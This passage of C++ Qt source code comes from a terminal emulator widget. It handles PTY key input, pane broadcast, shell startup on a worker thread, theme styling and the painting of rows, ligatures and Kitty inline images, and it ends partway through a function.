void TerminalWidget::ptyWrite(const QByteArray &data, bool isInput) {
    // Queued invoke so the PTY master FD is only touched on the worker
    // thread.
    if (isInput && hasPty()) {
        m_inputSent = true;
        notePromptInput();
    }
    if (m_ptyCaptureForTest) m_ptyCaptureForTest(data);
    if (!m_vtStream) return;
    QMetaObject::invokeMethod(m_vtStream, "write", Qt::QueuedConnection,
                              Q_ARG(QByteArray, data));
}

void TerminalWidget::sendKeyData(const QByteArray &data, const QKeyEvent *event) {
    // ANTS-5077 — every key that reaches the shell ends the same way: a stale
    // selection is cleared and broadcast mode copies the key to the other
    // panes. Ctrl+arrows, Ctrl+letters and autocomplete used to skip both,
    // so broadcast sent Ctrl+C to one pane only. ANTS-5224 — the event goes
    // to the broadcast, not `data`: `data` is encoded for this terminal's
    // modes, and a plain shell given Kitty codes runs them as commands.
    if (data.isEmpty() || !hasPty()) return;
    if (m_hasSelection) clearSelection();
    noteDraftKey(event, data);
    ptyWrite(data);
    if (event) noteModelCommandKey(*event);
    if (m_broadcastCallback) m_broadcastCallback(this, event, data);
    // ANTS-4272 — watch-only: the key is already written. Withheld while the
    // PTY is at a password prompt, or before the first read says it is not.
    if (event && pluginWants(PluginEvent::KeyPress) && m_vtStream
        && m_vtStream->keysShareable()
        && takeEventBudget(m_pluginKeyBudget, kPluginKeysPerSecond))
        emit pluginKey(QKeySequence(event->keyCombination())
                           .toString(QKeySequence::PortableText));
}

void TerminalWidget::goToBottom() {
    stopSmoothScroll();
    m_scrollOffset = 0;
    m_newOutputMarkerLine = -1;
    updateScrollBar();
}

// `event` is null for text from an input method.
void TerminalWidget::noteDraftKey(const QKeyEvent *event, const QByteArray &data) {
    m_lastUserKeystrokeMs = QDateTime::currentMSecsSinceEpoch();
    if (m_claudeQuestionActive || !m_lastDetectedRule.isEmpty()) return;   // the prompt takes it
    const int key = event ? event->key() : 0;
    const Qt::KeyboardModifiers mods = event ? event->modifiers() & ~Qt::KeypadModifier : Qt::NoModifier;
    const bool ctrlC = key == Qt::Key_C && mods == Qt::ControlModifier;
    if (key == Qt::Key_Escape || (ctrlC && m_claudeBusy)) {   // can hand queued text back
        if (m_enterWhileBusy) m_mayHoldDraft = true;
        m_onlyQueuedText = false;
        return;
    }
    if (key == Qt::Key_Backtab || (key >= Qt::Key_Left && key <= Qt::Key_Down)) return;
    const bool enter = (key == Qt::Key_Return || key == Qt::Key_Enter) && mods == Qt::NoModifier;
    if (enter && m_claudeBusy) {
        m_enterWhileBusy = true;
        m_onlyQueuedText = !m_trailingBackslash;
    } else if (enter || ctrlC) {
        m_enterWhileBusy = false;
        m_mayHoldDraft = enter && m_trailingBackslash;
    } else {
        m_mayHoldDraft = true;
        m_onlyQueuedText = false;
    }
    m_trailingBackslash = data.endsWith('\\') || (event && event->text().endsWith('\\'));
}

// ANTS-6437 — see lastModelCommandMs(). Sorts the key for the tracker; only
// a plain key counts as typed text, Enter or Tab.
void TerminalWidget::noteModelCommandKey(const QKeyEvent &event) {
    using ModelSwitchConfirm::TypedKey;
    const bool plain = !(event.modifiers()
        & (Qt::ShiftModifier | Qt::ControlModifier | Qt::AltModifier | Qt::MetaModifier));
    const QString text = event.text();
    const bool printable = !text.isEmpty()
        && std::all_of(text.begin(), text.end(), [](QChar c) { return c.isPrint(); });
    TypedKey kind = TypedKey::Other;
    if ((event.key() == Qt::Key_Return || event.key() == Qt::Key_Enter) && plain)
        kind = TypedKey::Enter;
    else if (event.key() == Qt::Key_Backspace && plain)
        kind = TypedKey::Backspace;
    else if (event.key() == Qt::Key_Tab && plain)
        kind = TypedKey::Tab;
    else if (printable && !(event.modifiers() & (Qt::ControlModifier | Qt::AltModifier)))
        kind = TypedKey::Text;
    if (ModelSwitchConfirm::feedModelCommandKey(m_modelCommandTracker, kind, text))
        m_lastModelCommandMs = QDateTime::currentMSecsSinceEpoch();
}

bool TerminalWidget::screenUsed() const {
    return m_inputSent || m_grid->scrollbackPushed() > m_pushedAtShellStart;
}

bool TerminalWidget::startShell(const QString &workDir, const QString &shell) {
    recalcGridSize();
    m_pushedAtShellStart = m_grid->scrollbackPushed();
    int rows = m_grid->rows();
    int cols = m_grid->cols();

    // Threaded parse path: PTY read + VT parse run on a worker thread;
    // parsed VtAction batches are shipped back via VtStream::batchReady
    // over a Qt::QueuedConnection. Grid and paint stay on GUI.
    m_parseThread = new QThread(this);
    m_parseThread->setObjectName("ants-vt-parse");
    m_vtStream = new VtStream();  // no parent — moved to worker thread
    // ANTS-8037 — tells this tab's prompts from a recorded session's.
    const QByteArray tabId = QUuid::createUuid().toByteArray(QUuid::Id128);
    m_grid->setOsc133TabId(tabId);
    m_vtStream->setOsc133TabId(tabId);
    m_vtStream->moveToThread(m_parseThread);
    // deleteLater on finished ensures VtStream is destroyed on the
    // worker thread (its Pty + QSocketNotifier must be torn down on
    // the thread that created them).
    connect(m_parseThread, &QThread::finished, m_vtStream, &QObject::deleteLater);
    connect(m_vtStream, &VtStream::batchReady, this, &TerminalWidget::onVtBatch,
            Qt::QueuedConnection);
    connect(m_vtStream, &VtStream::finished, this, &TerminalWidget::onPtyFinished,
            Qt::QueuedConnection);
    connect(m_vtStream, &VtStream::programExited, this, &TerminalWidget::onProgramExited,
            Qt::QueuedConnection);
    m_parseThread->start();

    bool ok = false;
    // Blocking-queued so startShell returns only after the shell is
    // actually forked — callers expect a synchronous contract.
    QMetaObject::invokeMethod(m_vtStream, "start", Qt::BlockingQueuedConnection,
                              Q_RETURN_ARG(bool, ok),
                              Q_ARG(QString, shell),
                              Q_ARG(QString, workDir),
                              Q_ARG(int, rows),
                              Q_ARG(int, cols));
    if (!ok) {
        // ANTS-5077 — tear the failed stream down now, so hasPty() is false
        // and nothing is queued to a stream with no shell behind it. The
        // stream is deleted on the worker (finished → deleteLater above).
        disconnect(m_vtStream, nullptr, this, nullptr);
        m_parseThread->quit();
        m_parseThread->wait();
        m_vtStream = nullptr;
        return false;
    }
    // Remember the forked PID: shellPid() reads -1 once the child is
    // reaped, and releaseTerminalShell still needs it after exit.
    m_lastShellPid = ptyChildPid();
    // Waits, so the PTY has its pixel size before the first paint.
    resizePty(rows, cols, Qt::BlockingQueuedConnection);
    return true;
}

void TerminalWidget::applyThemeColors(const Theme &theme) {
    const QColor &fg = theme.textPrimary, &bg = theme.bgPrimary;
    const QColor &cursorColor = theme.cursor, &accent = theme.accent, &border = theme.border;
    m_grid->setThemeColours(fg, bg, theme.ansi, &m_frozenScreenRows);
    m_cursorColor = cursorColor;

    // Cursor glow color (same as cursor, but only show in dark themes)
    m_cursorGlowColor = cursorColor;
    // Disable glow for light themes (bg luminance > 0.5)
    if (bg.lightnessF() > 0.5)
        m_cursorGlowColor = QColor();

    // Derive highlight colors from theme
    QColor accentColor = accent.isValid() ? accent : cursorColor;
    m_selectionBg = accentColor;
    m_selectionFg = bg;
    m_urlColor = accentColor;
    m_bracketHighlightBg = border.isValid() ? border : accentColor.darker(150);

    // Search highlights: derive from accent
    m_searchHighlightBg = accentColor.lighter(140);
    m_searchHighlightFg = bg;
    m_searchCurrentBg = accentColor;
    m_searchCurrentFg = bg;

    if (m_searchVisible) applySearchBarStyle();

    // ANTS-1984 — re-theme the floating scroll-to-bottom chip on every
    // theme change (it used to keep hard-coded rgba colours).
    styleScrollToBottomButton(bg, fg, accentColor, border);

    QPalette pal = palette();
    pal.setColor(QPalette::Window, bg);
    pal.setColor(QPalette::Base, bg);
    setPalette(pal);

    update();
}

// ANTS-1984 — build the scroll-to-bottom chip's stylesheet from the active
// theme colours (a lifted, semi-transparent surface over the terminal
// content) rather than the old hard-coded rgba literals. The structural
// padding/size resets (ANTS-1326) override the app-wide `QPushButton`
// padding/min-width so the round 32px chip isn't clipped on the Qt 6.7+
// stylesheet renderer; scoped via the #scrollToBottomBtn object name so
// the reset can't leak to other buttons.
void TerminalWidget::styleScrollToBottomButton(const QColor &bg, const QColor &fg,
                                               const QColor &accent,
                                               const QColor &border) {
    const QColor surface = bg.lightnessF() > 0.5 ? bg.darker(112) : bg.lighter(170);
    const QColor brd = border.isValid() ? border : accent;
    const QString surfaceRgba = QStringLiteral("rgba(%1,%2,%3,210)")
        .arg(surface.red()).arg(surface.green()).arg(surface.blue());
    // Each 32px circular chip carries its own ID-scoped stylesheet with an
    // explicit padding/min/max reset (ANTS-1326) so the app-wide QPushButton
    // cascade can't inflate/clip it. The three near-identical blocks are kept
    // inline — NOT a %1-parameterised loop — on purpose: the ANTS-1326
    // scroll_to_bottom_chip_size and ANTS-1330 prompt_jump_chip source-grep
    // tests assert the literal `QPushButton#<id> {` reset blocks, which a
    // parameterised selector would hide. Each chip is null-guarded on its own
    // pointer (do not gate the ANTS-1330 prompt chips on m_scrollToBottomBtn —
    // they are distinct widgets constructed alongside it).
    if (m_scrollToBottomBtn) {
        m_scrollToBottomBtn->setStyleSheet(QStringLiteral(
            "QPushButton#scrollToBottomBtn {"
            " background: %1; color: %2;"
            " border: 1px solid %3;"
            " border-radius: 16px; font-size: 14px;"
            " padding: 0; min-width: 32px; max-width: 32px;"
            " min-height: 32px; max-height: 32px; }"
            "QPushButton#scrollToBottomBtn:hover {"
            " background: %4; color: %5; }")
            .arg(surfaceRgba, fg.name(), brd.name(), accent.name(), bg.name()));
    }
    if (m_promptPrevBtn) {
        m_promptPrevBtn->setStyleSheet(QStringLiteral(
            "QPushButton#promptPrevBtn {"
            " background: %1; color: %2;"
            " border: 1px solid %3;"
            " border-radius: 16px; font-size: 14px;"
            " padding: 0; min-width: 32px; max-width: 32px;"
            " min-height: 32px; max-height: 32px; }"
            "QPushButton#promptPrevBtn:hover {"
            " background: %4; color: %5; }")
            .arg(surfaceRgba, fg.name(), brd.name(), accent.name(), bg.name()));
    }
    if (m_promptNextBtn) {
        m_promptNextBtn->setStyleSheet(QStringLiteral(
            "QPushButton#promptNextBtn {"
            " background: %1; color: %2;"
            " border: 1px solid %3;"
            " border-radius: 16px; font-size: 14px;"
            " padding: 0; min-width: 32px; max-width: 32px;"
            " min-height: 32px; max-height: 32px; }"
            "QPushButton#promptNextBtn:hover {"
            " background: %4; color: %5; }")
            .arg(surfaceRgba, fg.name(), brd.name(), accent.name(), bg.name()));
    }
}

bool TerminalWidget::event(QEvent *event) {
    if (event->type() == QEvent::KeyPress) {
        QKeyEvent *ke = static_cast<QKeyEvent *>(event);
        if (ke->key() == Qt::Key_Tab || ke->key() == Qt::Key_Backtab) {
            keyPressEvent(ke);
            return true;
        }
        // Scratchpad fallback for when the TerminalWidget itself holds focus
        // with the scratchpad open; the common case (edit focused) is
        // handled in eventFilter(). ANTS-1656.
        if (m_scratchpad && m_scratchpad->isVisible() && handleScratchpadKey(ke))
            return true;
    }
    return QWidget::event(event);
}

// A finished command's run time as the block chrome shows it: "850ms",
// "4.2s" or "3m7s" style. ANTS-5077 — the stamps are wall-clock, so a
// backwards clock step clamps to zero rather than showing a negative time.
namespace {
QString formatCommandDuration(qint64 startMs, qint64 endMs) {
    const qint64 ms = qMax<qint64>(0, endMs - startMs);
    if (ms < 1000) return QString("%1ms").arg(ms);
    if (ms < 60000) return QString("%1s").arg(ms / 1000.0, 0, 'f', 1);
    return QString("%1m%2s").arg(ms / 60000).arg((ms % 60000) / 1000);
}

// ANTS-7083 — a command shows its exit status once it has finished with a
// readable code: green for exit 0, red otherwise. The prompt-line stripe, the
// command-mark gutter and the block menu's header all decide it here.
bool exitStatusShown(const PromptRegion &pr) {
    return pr.commandEndMs > 0 && pr.exitCodeKnown;
}

QColor exitStatusColor(const PromptRegion &pr) {
    return pr.exitCode == 0 ? QColor(kCommandSuccessRgb) : QColor(kCommandFailureRgb);
}
}  // namespace

void TerminalWidget::paintEvent(QPaintEvent *event) {
    ++m_paintFrame;   // ANTS-7381 — scaledKittyImage keeps what this paint draws
    // ANTS-3461 — catch multi-second paint stalls (debug-gated, zero-cost off).
    StallGuard stallGuard("paintEvent");
    if (stallGuard.armed())
        stallGuard.setContext(QString::asprintf(
            " grid=%dx%d scrollOff=%d", m_grid->rows(), m_grid->cols(),
            m_scrollOffset).toUtf8());

    // ANTS-5134 — bench_startup times launch to first paint. With
    // ANTS_PERF_FIRST_PAINT set, the first terminal paint of the process
    // queues a marker on stderr and a quit, both after this paint finishes.
    // Unset, it is one static read per paint.
    static const bool perfFirstPaint =
        qEnvironmentVariableIsSet("ANTS_PERF_FIRST_PAINT");
    static bool perfFirstPaintSent = false;
    if (perfFirstPaint && !perfFirstPaintSent) {
        perfFirstPaintSent = true;
        QMetaObject::invokeMethod(qApp, [] {
            std::fputs("ANTS_PERF_FIRST_PAINT\n", stderr);
            std::fflush(stderr);
            QCoreApplication::quit();
        }, Qt::QueuedConnection);
    }

    QPainter p(this);
    p.setFont(m_font);

    PaintFrame f(currentView());
    f.rows = m_grid->rows();
    f.cols = m_grid->cols();
    f.defaultBg = m_grid->defaultBg();

    // Per-pixel alpha for terminal background transparency (driven by Opacity setting).
    // CompositionMode_Source REPLACES the destination pixel rather than blending,
    // which is the right semantic for the first-frame fill: the QWidget backing
    // store hands us an undefined pixel buffer for the first paint of a region,
    // and on translucent compositors (Wayland with KWin's blur, X11 with picom)
    // SourceOver against undefined would mix unpredictable values into the alpha.
    // Source guarantees `bgFill.alpha()` lands as-is. The trailing flip back to
    // SourceOver lets every cell + glyph layer above this composite normally.
    QColor bgFill = f.defaultBg;
    f.effectiveAlpha = static_cast<int>(255 * m_backgroundOpacity);
    if (f.effectiveAlpha < 255)
        bgFill.setAlpha(f.effectiveAlpha);
    // ANTS-3454 — honour the damage rect. blinkCursor (the only partial
    // update(rect) caller) invalidates just the cursor cell; Qt already clips
    // the pixels, but filling the whole widget and shaping every row below is
    // wasted work. Fill only the damaged region and, further down, walk only
    // the rows it touches. A full update() sends a full-widget rect, so this is
    // a no-op for output-driven and every other full repaint.
    const QRect damage = event->rect();
    p.setCompositionMode(QPainter::CompositionMode_Source);
    p.fillRect(damage, bgFill);
    p.setCompositionMode(QPainter::CompositionMode_SourceOver);

    paintBackgroundImage(p);
    paintBadge(p);

    f.scrollbackSize = m_grid->scrollbackSize();

    f.bracket = (m_scrollOffset == 0) ? findMatchingBracket() : BracketPair{-1,-1,-1,-1};
    m_paintedBracket = f.bracket;  // ANTS-3464 — the next harvest clears these rows
    // A scrolled-up paint skips the lookup but still clears m_spanCacheDirty
    // below, so the cached pair cannot tell what changed meanwhile.
    if (m_scrollOffset != 0) m_cachedBracketCursorRow = -1;

    // Invalidate span caches if content changed since last paint
    if (m_spanCacheDirty)
        invalidateSpanCaches();
    // ANTS-6492 — outside the dirty check: scrolling does not set it.
    if (m_urlSpanCache.size() > kMaxSpanCacheLines ||
        m_hlSpanCache.size() > kMaxSpanCacheLines) {
        m_urlSpanCache.clear();
        m_hlSpanCache.clear();
    }

    // Order the selection bounds once per frame, not once per cell.
    f.hasSelection = m_hasSelection;
    f.selection = orderedSelection();

    // ANTS-3454 — bound the per-row shape+draw to the rows the damage rect
    // touches (see the damage-bounded fill above). Floor-divide the damage
    // top/bottom into row indices; a full-height damage yields [0, rows-1]
    // unchanged, so full repaints are untouched. relBot < 0 (damage entirely
    // in the top padding) gives lastRow = -1 and the loop is skipped.
    int firstRow = 0;
    int lastRow = f.rows - 1;
    if (m_cellHeight > 0) {
        const int relTop = damage.top() - gridTop();
        const int relBot = damage.bottom() - gridTop();
        firstRow = relTop > 0 ? std::min(f.rows - 1, relTop / m_cellHeight) : 0;
        lastRow = relBot >= 0 ? std::min(f.rows - 1, relBot / m_cellHeight) : -1;
    }
    lastRow = std::min(lastRow, f.view.count() - 1);
    for (int vr = firstRow; vr <= lastRow; ++vr)
        paintRow(p, f, vr);

    // Overlays, back to front: each helper returns at once when its
    // overlay is off.
    paintBookmarkMarkers(p, f);
    paintPromptChrome(p, f);
    paintInlineImages(p, f);
    paintCursor(p, f);
    paintSuggestionGhost(p, f);
    paintPreedit(p, f);

    // Dim overlay for unfocused split panes
    if (!m_hasFocus && parentWidget() && qobject_cast<QSplitter *>(parentWidget())) {
        QColor dim(0, 0, 0, 35);
        p.fillRect(rect(), dim);
    }

    // Visual bell flash overlay
    if (m_bellFlashActive) {
        QColor flash = m_grid->defaultFg();
        flash.setAlpha(40);
        p.fillRect(rect(), flash);
    }

    paintNewOutputMarker(p, f);
    paintQuickSelect(p, f);
    paintStickyHeader(p, f);
    paintPerfOverlay(p, f);
    paintCommandMarkGutter(p, f);
    paintProgressStrip(p);
}

// Background image (rendered behind all content)
void TerminalWidget::paintBackgroundImage(QPainter &p) const {
    if (m_backgroundImage.isNull()) return;
    p.setOpacity(0.15); // subtle background
    // ANTS-5077 — the image was pre-scaled to cover the widget with its
    // aspect kept (setBackgroundImage); draw its centred widget-sized
    // part instead of stretching the whole image back onto rect().
    const QRect bgSrc(QPoint((m_backgroundImage.width() - width()) / 2,
                             (m_backgroundImage.height() - height()) / 2),
                      size());
    p.drawImage(rect(), m_backgroundImage,
                bgSrc.intersected(m_backgroundImage.rect()));
    p.setOpacity(1.0);
}

// Badge watermark (large semi-transparent text in background)
void TerminalWidget::paintBadge(QPainter &p) const {
    if (m_badgeText.isEmpty()) return;
    p.setFont(m_badgeFont);  // ANTS-1207 — cached in updateFontMetrics
    QColor badgeColor = m_grid->defaultFg();
    badgeColor.setAlpha(20);
    p.setPen(badgeColor);
    QRect badgeRect = rect().adjusted(0, 0, -20, -20);
    p.drawText(badgeRect, Qt::AlignBottom | Qt::AlignRight, m_badgeText);
    p.setFont(m_font);
}

// One view row: cell backgrounds, then text runs, then underline and
// strikethrough, all coloured by selection, search, bracket, URL and
// highlight-rule state.
void TerminalWidget::paintRow(QPainter &p, const PaintFrame &f, int vr) {
    const int globalLine = f.view.lineAt(vr);
    const int px_y = gridTop() + vr * m_cellHeight;

    // URL spans — use cache to avoid per-frame regex matching
    const auto &urlSpans = urlSpansForLine(globalLine);
    const auto &hlSpans = highlightSpansForLine(globalLine);

    // ANTS-3457 — precompute this row's search-match spans once instead
    // of a per-cell std::lower_bound (once probed for every painted
    // cell). Mirrors the urlSpans/hlSpans per-row caching
    // above. m_searchMatches is empty when no search is active, so this
    // hoists the (short-circuited) probe out of the column loop entirely.
    m_paintSearchSpans.clear();
    if (!m_searchMatches.empty()) {
        auto sm = std::lower_bound(m_searchMatches.begin(), m_searchMatches.end(),
            globalLine, [](const SearchMatch &m, int gl) { return m.globalLine < gl; });
        for (; sm != m_searchMatches.end() && sm->globalLine == globalLine; ++sm)
            m_paintSearchSpans.push_back({sm->col, sm->col + sm->length});
    }
    // (isCellCurrentMatch stays per-cell — it is O(1), a single index +
    // compare, not the std::lower_bound this item targets.)

    // --- Ligature-aware text rendering ---
    // We accumulate runs of same-attribute cells and draw them together
    // to let Qt apply font ligatures (JetBrains Mono, Fira Code, etc.).
    // 0.7.9 — codepoints are accumulated into a char32_t buffer and
    // converted to QString once per run at draw time, instead of calling
    // QString::fromUcs4() per cell and reallocating a per-run QString on
    // each append. Saves N per-frame small-QString constructions in the
    // common case of ASCII-only TUI output.
    // ANTS-1779 — m_paintRuns / m_paintCps are members reused across
    // rows and frames; clear() retains capacity so the per-row run
    // vector and the codepoint arena are no longer reallocated every
    // row of every frame. `current` is a small POD descriptor that
    // records its codepoint slice as [cpStart, cpStart+cpLen) into
    // m_paintCps rather than owning a nested vector.
    m_paintRuns.clear();
    m_paintCps.clear();
    m_placeholderRuns.clear();
    kittyph::Cell leftPlaceholder;
    PaintTextRun current{};
    current.startCol = 0;
    bool currentValid = false;

    // ANTS-1180: coalesce contiguous same-bg cells into a single
    // fillRect. Previously the inner loop called fillRect once
    // per non-default-bg cell — a fully-styled vim status line
    // (cols × N) at every paint. Same shape as the TextRun
    // aggregation above, applied to backgrounds.
    int bgRunStartX = 0;
    int bgRunWidth = 0;   // 0 == no run active
    QColor bgRunColor;
    // Paint the pending bg run, if any. ANTS-1864 — Source mode so a
    // semi-transparent cell bg REPLACES the destination alpha rather
    // than compositing on top of the base fill (SourceOver would
    // double-count alpha, making coloured cells visibly more opaque
    // than the surrounding terminal area on translucent windows).
    // alpha=255 cells (selection, searchMatch): Source and SourceOver
    // are equivalent when src.a==1 so no regression.
    auto flushBgRun = [&] {
        if (bgRunWidth <= 0) return;
        if (bgRunColor.alpha() < 255)
            p.setCompositionMode(QPainter::CompositionMode_Source);
        p.fillRect(bgRunStartX, px_y, bgRunWidth, m_cellHeight, bgRunColor);
        if (bgRunColor.alpha() < 255)
            p.setCompositionMode(QPainter::CompositionMode_SourceOver);
    };

    const GlobalRow lineCells = globalRow(globalLine);   // ANTS-7311 — once per row
    for (int col = 0; col < f.cols; ++col) {
        int px_x = m_padding + col * m_cellWidth;

        const Cell &c = lineCells.cell(col);
        QColor fg = c.attrs.fg;
        QColor bg = c.attrs.bg;
        if (c.attrs.inverse) std::swap(fg, bg);
        if (c.attrs.dim) fg = fg.darker(150);

        bool isUrl = false;
        bool isHoveredUrl = false;
        for (const auto &u : urlSpans) {
            if (col >= u.startCol && col <= u.endCol) {
                isUrl = true;
                // Check if this URL span is being hovered
                if (m_hoverGlobalLine == globalLine &&
                    m_hoverCol >= u.startCol && m_hoverCol <= u.endCol)
                    isHoveredUrl = true;
                break;
            }
        }

        // Apply highlight rules
        for (const auto &hl : hlSpans) {
            if (col >= hl.start && col <= hl.end) {
                if (hl.fg.isValid()) fg = hl.fg;
                if (hl.bg.isValid()) bg = hl.bg;
                break;
            }
        }

        const bool selected = f.hasSelection && f.selection.contains(globalLine, col);
        // ANTS-1841 — compute the search-match predicate once per cell
        // (used here AND at the opacity check below). ANTS-3457 — the
        // spans are now precomputed per row (m_paintSearchSpans), so the
        // per-cell test is a walk of this row's (typically 0) match
        // ranges rather than a std::lower_bound into all matches.
        // `!selected` short-circuits it for selected cells (which never
        // reach the opacity branch anyway), so this is non-pessimizing.
        const bool searchMatch = !selected && [&] {
            for (const auto &s : m_paintSearchSpans)
                if (col >= s.first && col < s.second) return true;
            return false;
        }();
        if (selected) {
            fg = m_selectionFg;
            bg = m_selectionBg;
        } else if (isCellCurrentMatch(globalLine, col)) {
            fg = m_searchCurrentFg;
            bg = m_searchCurrentBg;
        } else if (searchMatch) {
            fg = m_searchHighlightFg;
            bg = m_searchHighlightBg;
        } else if ((globalLine == f.bracket.line1 && col == f.bracket.col1) ||
                   (globalLine == f.bracket.line2 && col == f.bracket.col2)) {
            bg = m_bracketHighlightBg;
        } else if (isUrl) {
            fg = m_urlColor;
        }

        // Paint cell background (wide chars get double-width bg).
        // ANTS-1180: coalesce — extend the active bg run if the
        // colour matches; otherwise flush the previous run with
        // one fillRect and start a new one. Default-bg cells
        // flush whatever was running and don't open a new run.
        int cellDrawWidth = c.isWideChar ? m_cellWidth * 2 : m_cellWidth;
        QColor cellBg;
        bool wantBgFill = false;
        if (bg != f.defaultBg) {
            cellBg = bg;
            if (f.effectiveAlpha < 255 && !selected && !searchMatch)
                cellBg.setAlpha(f.effectiveAlpha);
            wantBgFill = true;
        }
        if (wantBgFill && bgRunWidth > 0 && cellBg == bgRunColor) {
            // ANTS-4456 — a wide char's LEAD cell already contributes
            // both columns, so its continuation cell must add nothing
            // when it extends the same run. Adding a third cell width
            // per wide char pushed the fill one column right for each
            // of them, cumulatively: a selection over CJK or emoji
            // highlighted N columns too far. The continuation cell can
            // still OPEN a run of its own in the else branch below,
            // which is the split-selection case and is meant to paint.
            if (!c.isWideCont)
                bgRunWidth += cellDrawWidth;
        } else {
            flushBgRun();
            if (wantBgFill) {
                bgRunStartX = px_x;
                bgRunWidth = cellDrawWidth;
                bgRunColor = cellBg;
            } else {
                bgRunWidth = 0;
            }
        }

        // Everything below draws a glyph or its decoration. A wide
        // character's continuation cell has neither: its lead cell drew
        // both columns. Per-cell work that must reach that cell goes above.
        if (c.isWideCont) continue;

        // ANTS-7203 — a Kitty Unicode placeholder draws part of an image, not
        // a glyph, and ends the text run as a space does.
        if (c.codepoint == kittyph::kPlaceholder) {
            if (currentValid && current.cpLen > 0) m_paintRuns.push_back(current);
            currentValid = false;
            // ANTS-7204 — a palette colour stands for its index.
            const auto idOf = [](CellColor colour) {
                const int index = colour.paletteIndex();
                return index >= 0 ? static_cast<QRgb>(index) : colour.rgba();
            };
            leftPlaceholder = kittyph::resolve(
                leftPlaceholder, c.attrs.fg.isValid(), idOf(c.attrs.fg),
                c.attrs.underlineColor.isValid(), idOf(c.attrs.underlineColor),
                lineCells.combining(col));
            const kittyph::Cell &ph = leftPlaceholder;
            if (!ph.valid) continue;
            if (!m_placeholderRuns.empty()) {
                PlaceholderRun &r = m_placeholderRuns.back();
                if (r.startCol + r.count == col && r.imageId == ph.imageId &&
                    r.placementId == ph.placementId && r.row == ph.row &&
                    r.col + r.count == ph.col) {
                    ++r.count;
                    continue;
                }
            }
            m_placeholderRuns.push_back({col, 1, ph.imageId, ph.placementId, ph.row, ph.col});
            continue;
        }
        leftPlaceholder = {};

        // Determine if this cell continues the current run
        bool sameAttrs = currentValid &&
            fg == current.fg && bg == current.bg &&
            c.attrs.bold == current.bold &&
            c.attrs.italic == current.italic &&
            c.attrs.underline == current.underline &&
            c.attrs.strikethrough == current.strikethrough &&
            isUrl == current.isUrl;

        if (c.codepoint != ' ' && c.codepoint != 0) {
            if (!sameAttrs) {
                if (currentValid && current.cpLen > 0) {
                    m_paintRuns.push_back(current);
                }
                current = PaintTextRun{};
                current.startCol = col;
                current.cpStart = static_cast<int>(m_paintCps.size());
                current.cpLen = 0;
                current.fg = fg;
                current.bg = bg;
                current.bold = c.attrs.bold;
                current.italic = c.attrs.italic;
                current.underline = c.attrs.underline;
                current.strikethrough = c.attrs.strikethrough;
                current.isUrl = isUrl;
                currentValid = true;
            }
            m_paintCps.push_back(static_cast<char32_t>(c.codepoint));
            ++current.cpLen;
            if (auto *comb = lineCells.combining(col)) {
                for (uint32_t combCp : *comb) {
                    m_paintCps.push_back(static_cast<char32_t>(combCp));
                    ++current.cpLen;
                }
            }
        } else {
            // Space or null breaks the run
            if (currentValid && current.cpLen > 0) {
                m_paintRuns.push_back(current);
                currentValid = false;
            }
        }

        paintCellDecorations(p, c, fg, px_x, px_y, isHoveredUrl);
    }

    // Flush last run
    if (currentValid && current.cpLen > 0) {
        m_paintRuns.push_back(current);
    }

    // ANTS-1180: flush trailing bg-fill run for this row.
    flushBgRun();

    paintPlaceholderRuns(p, px_y);
    drawTextRuns(p, px_y);
}

// ANTS-7203 — each placeholder run shows the part of its image that its cells
// cover in the placement's box, the image fitted to the box with its aspect
// ratio kept.
void TerminalWidget::paintPlaceholderRuns(QPainter &p, int px_y) {
    if (m_placeholderRuns.empty()) return;
    const qreal dpr = devicePixelRatioF();
    const QSizeF cell(m_cellWidth, m_cellHeight);
    for (const PlaceholderRun &run : m_placeholderRuns) {
        const QImage *image = m_grid->kittyImage(run.imageId);
        const KittyVirtualPlacement *placement =
            m_grid->kittyVirtualPlacement(run.imageId, run.placementId);
        if (!image || image->isNull() || !placement) continue;
        const QSize box = kittyph::boxCells(placement->cols, placement->rows,
                                            image->size(), cell * dpr);
        const QRectF fit = kittyph::fitRect(
            image->size(), QSizeF(box.width() * cell.width(), box.height() * cell.height()));
        const kittyph::Slice s = kittyph::slice(cell, fit, run.row, run.col, run.count);
        if (s.dst.isEmpty()) continue;
        // Drawn from a copy scaled once to its shown size, so rows meet
        // without seams; an outsized box draws from the image itself.
        const QSize shown = (fit.size() * dpr).toSize();
        const bool prescale = shown.width() <= TerminalGrid::MAX_IMAGE_DIM * 2 &&
                              shown.height() <= TerminalGrid::MAX_IMAGE_DIM * 2;
        const QImage &source = prescale ? scaledKittyImage(run.imageId, *image, shown) : *image;
        if (source.isNull()) continue;
        const qreal k = source.width() / fit.width();  // source pixels per box unit
        const QPointF boxOrigin(m_padding + (run.startCol - run.col) * cell.width(),
                                px_y - run.row * cell.height());
        p.drawImage(s.dst.translated(boxOrigin), source,
                    QRectF(s.src.topLeft() * k, s.src.size() * k));
    }
}

const QImage &TerminalWidget::scaledKittyImage(uint32_t id, const QImage &source, QSize size) {
    const qint64 key = source.cacheKey();
    for (ScaledKittyImage &s : m_scaledKittyImages)
        if (s.id == id && s.cacheKey == key && s.size == size) {
            s.lastFrame = m_paintFrame;
            return s.image;
        }
    // ANTS-7381 — past kKept copies the one drawn longest ago goes, but not
    // one this paint drew, so more images on screen than kKept are each
    // scaled once rather than every frame. kMaxBytes bounds that growth.
    // A copy over it alone is not made: the caller draws from the source.
    constexpr size_t kKept = 8;
    constexpr qint64 kMaxBytes = qint64{64} << 20;
    qint64 bytes = qint64{4} * size.width() * size.height();
    if (bytes > kMaxBytes) return source;
    for (const ScaledKittyImage &s : m_scaledKittyImages) bytes += s.image.sizeInBytes();
    while (!m_scaledKittyImages.empty()) {
        const auto oldest = std::min_element(
            m_scaledKittyImages.begin(), m_scaledKittyImages.end(),
            [](const ScaledKittyImage &a, const ScaledKittyImage &b) {
                return a.lastFrame < b.lastFrame;
            });
        const bool tooMany = m_scaledKittyImages.size() >= kKept && oldest->lastFrame != m_paintFrame;
        if (!tooMany && bytes <= kMaxBytes) break;
        bytes -= oldest->image.sizeInBytes();
        m_scaledKittyImages.erase(oldest);
    }
    ++m_kittyScaleCount;
    m_scaledKittyImages.push_back(
        {id, key, size, source.scaled(size, Qt::IgnoreAspectRatio, Qt::SmoothTransformation),
         m_paintFrame});
    return m_scaledKittyImages.back().image;
}

// A cell's underline and strikethrough.
void TerminalWidget::paintCellDecorations(QPainter &p, const Cell &c,
                                          const QColor &fg, int px_x, int px_y,
                                          bool isHoveredUrl) const {
    const int cellDrawWidth = c.isWideChar ? m_cellWidth * 2 : m_cellWidth;

    // 0.6.22 — render-side filter: cell decorations (underline /
    // strikethrough) are visually meaningful only on cells that
